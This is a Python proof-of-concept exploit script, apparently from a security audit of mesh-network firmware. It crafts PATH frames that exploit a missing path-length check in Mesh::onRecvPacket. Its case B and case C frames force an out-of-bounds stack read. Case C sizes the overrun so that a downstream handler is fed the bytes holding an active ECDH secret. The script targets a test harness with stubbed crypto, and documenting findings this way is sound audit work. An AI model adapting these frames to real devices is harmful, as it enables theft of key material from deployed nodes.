#!/usr/bin/env python3
"""Craft a PATH frame that triggers F-02 (missing isValidPathLen) in src/Mesh.cpp.

After MAC verification + AES decrypt, Mesh::onRecvPacket reads:

    uint8_t path_len = data[k++];
    uint8_t hash_size = (path_len >> 6) + 1;   // unchecked: can be 4
    uint8_t hash_count = path_len & 63;
    uint8_t* path = &data[k]; k += hash_size*hash_count;   // up to 252
    uint8_t extra_type = data[k++] & 0x0F;     // OOB on data[MAX_PACKET_PAYLOAD]
    uint8_t* extra = &data[k];

With path_len = 0xFF (hash_size=4, hash_count=63), k advances to 253. The
following read of data[253] is 69 bytes past the 184-byte stack buffer.

Usage:

    pio run -e native_node
    python3 harness/poc_f02_path.py | \\
        ./.pio/build/native_node/program --peer 5500

The harness's identity-cipher AES stub means the plaintext bytes here are
also the ciphertext on the wire; the SHA256 stub HMAC is deterministic
(XOR-based), so we compute the matching MAC ourselves.
"""
import struct
import sys

ROUTE_DIRECT = 0x02
PAYLOAD_TYPE_PATH = 0x08

SELF_HASH_BYTE = 0xAA   # matches harness/main.cpp self_id prefix
PEER_HASH_BYTE = 0x55   # supplied to harness via --peer 5500
CIPHER_MAC_SIZE = 2


def make_header(route: int, ptype: int, ver: int = 0) -> int:
    return (route & 0x03) | ((ptype & 0x0F) << 2) | ((ver & 0x03) << 6)


def stub_hmac(ciphertext: bytes, mac_size: int) -> bytes:
    """Mirror test/mocks/SHA256.h's deterministic HMAC: accum = XOR of
    all bytes; hash[i] = accum ^ i."""
    accum = 0
    for b in ciphertext:
        accum ^= b
    return bytes([(accum ^ i) & 0xFF for i in range(mac_size)])


def path_frame(plaintext: bytes, label: str) -> bytes:
    assert len(plaintext) % 16 == 0, "plaintext must be a multiple of 16 bytes"
    header = make_header(ROUTE_DIRECT, PAYLOAD_TYPE_PATH)
    # ROUTE_DIRECT + path_len=0 means getPathHashCount()==0, so onRecvPacket
    # falls through to the default switch where the F-02 case lives.
    path_len = 0
    dest_hash = SELF_HASH_BYTE
    src_hash = PEER_HASH_BYTE

    # Identity cipher: ciphertext == plaintext
    ciphertext = plaintext
    mac = stub_hmac(ciphertext, CIPHER_MAC_SIZE)

    payload = bytes([dest_hash, src_hash]) + mac + ciphertext
    frame = bytes([header, path_len]) + payload

    sys.stdout.write(
        f"# {label}: plaintext[0]=0x{plaintext[0]:02x} "
        f"(hash_size={(plaintext[0] >> 6) + 1}, hash_count={plaintext[0] & 63}) "
        f"=> post-decrypt k = 1 + hash_size*hash_count "
        f"= {1 + ((plaintext[0] >> 6) + 1) * (plaintext[0] & 63)}, "
        f"data[k] is {'OOB' if 1 + ((plaintext[0] >> 6) + 1) * (plaintext[0] & 63) >= 184 else 'in bounds'}\n"
    )
    return frame


def emit(frame: bytes):
    sys.stdout.write(frame.hex() + "\n")


# Case A: well-formed PATH (hash_size=1, hash_count=0) - benign baseline.
# data[1] is the extra_type byte (in bounds). Exercises the decrypt path.
plain_a = bytes([0x00]) + bytes(15)
emit(path_frame(plain_a, "baseline-valid-PATH"))

# Case B: F-02 trigger, single block of plaintext. path_len=0xFF -> hash_size=4
# (no validity check), hash_count=63. k advances to 253; the read of data[253]
# overruns by 69. extra_len = (uint8_t)(16 - 254) = 18, so the firmware's
# downstream `onContactResponse(extra, 18)` only processes the 18 bytes *before*
# where the active ECDH secret sits (the secret begins at extra[+18]).
plain_b = bytes([0xFF]) + bytes(15)
emit(path_frame(plain_b, "f02-stack-oob-read-1block"))

# Case C: F-02 trigger, MAX plaintext (11 blocks = 176 bytes). extra_len now
# = (uint8_t)(176 - 254) = 178, so the downstream consumer is fed 178 bytes
# starting from extra. The secret lives at extra[+18..+49], well inside the
# 178-byte window. The extra 0xAB byte at offset 1 just changes the XOR
# packet-hash so the stub SimpleMeshTables doesn't flag it as a duplicate
# of case B (the stub SHA256 is plain XOR, not collision-resistant).
plain_c = bytes([0xFF, 0xAB]) + bytes(11 * 16 - 2)
emit(path_frame(plain_c, "f02-stack-oob-read-max"))
